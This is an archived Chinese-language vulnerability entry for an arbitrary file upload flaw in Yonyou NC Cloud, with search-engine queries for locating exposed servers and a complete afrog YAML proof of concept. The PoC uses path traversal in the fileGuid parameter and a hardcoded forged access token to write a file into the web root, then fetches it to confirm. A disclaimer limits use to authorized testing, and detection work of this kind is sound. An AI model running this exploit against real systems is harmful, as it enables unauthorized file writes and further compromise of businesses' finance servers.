---
title: 'yonyou-nccloud-ncchr-fileupload: 用友财务系统任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友NC_cloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nccloud-ncchr-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/VjMfW_ndEG-6cSUeT-RcuCTgGYQpXiIDrOiZNsfik7yfGZ-5g71ejUMevnEwolDjnB2engNgWy7KkwV9xhZGz9QDQd4aM2yIXItl8Jbm7eod2Kv6-p2FHgt05MykSuDSt4RtoXb_
references:
- https://www.cnblogs.com/pursue-security/p/17775858.html
- https://github.com/zan8in/pocwiki/blob/main/%E7%94%A8%E5%8F%8BNC-Cloud_uploadChunk_%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2220744.html
- https://www.cnblogs.com/spmonkey/p/18013613
- https://mrxn.net/jswz/yonyou-ncc-LfwFileUploadServlet-rce.html
- https://zhuanlan.zhihu.com/p/2004168087210063567
- https://stack.chaitin.com/vuldb/detail/173502db-05bd-421b-a73a-2dc286f238f3
- https://www.saury.net/1267.html
---

# yonyou-nccloud-ncchr-fileupload: 用友财务系统任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VjMfW_ndEG-6cSUeT-RcuCTgGYQpXiIDrOiZNsfik7yfGZ-5g71ejUMevnEwolDjnB2engNgWy7KkwV9xhZGz9QDQd4aM2yIXItl8Jbm7eod2Kv6-p2FHgt05MykSuDSt4RtoXb_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友NC_cloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友财务系统任意文件上传漏洞FOFA: app="用友-NC-Cloud"ZoomEye: app:"Yonyou NC Cloud"Hunter: web.body="uap/rbac"

## PoC

```yaml
id: yonyou-nccloud-ncchr-fileupload

info:
  name: 用友财务系统任意文件上传漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    用友财务系统任意文件上传漏洞
    FOFA: app="用友-NC-Cloud"
    ZoomEye: app:"Yonyou NC Cloud"
    Hunter: web.body="uap/rbac"
  tags: yonyou,nccloud,fileupload
  created: 2023/11/22

set:
  randstr: randomLowercase(6)
  randbody: randomLowercase(30)
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /ncchr/pm/fb/attachment/uploadChunk?fileGuid=/../../../nccloud/&chunk=1&chunks=1
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
        accessTokenNcc: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyaWQiOiIxIn0.F5qVK-ZZEgu3WjlzIANk2JXwF49K5cBruYMnIOxItOQ
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\".{{randstr}}.htm\"\r\n\
        \r\n\
        {{randbody}}\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: true
  r1:
    request:
      method: GET
      path: /nccloud/.{{randstr}}.htm
    expression: response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-nccloud-ncchr-fileupload-用友财务系统任意文件上传漏洞.yaml`](../../pocs/2025/2025_yonyou-nccloud-ncchr-fileupload-用友财务系统任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nccloud-ncchr-fileupload.yaml
- https://www.cnblogs.com/pursue-security/p/17775858.html
- https://github.com/zan8in/pocwiki/blob/main/%E7%94%A8%E5%8F%8BNC-Cloud_uploadChunk_%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2220744.html
- https://www.cnblogs.com/spmonkey/p/18013613
- https://mrxn.net/jswz/yonyou-ncc-LfwFileUploadServlet-rce.html
- https://zhuanlan.zhihu.com/p/2004168087210063567
- https://stack.chaitin.com/vuldb/detail/173502db-05bd-421b-a73a-2dc286f238f3
- https://www.saury.net/1267.html
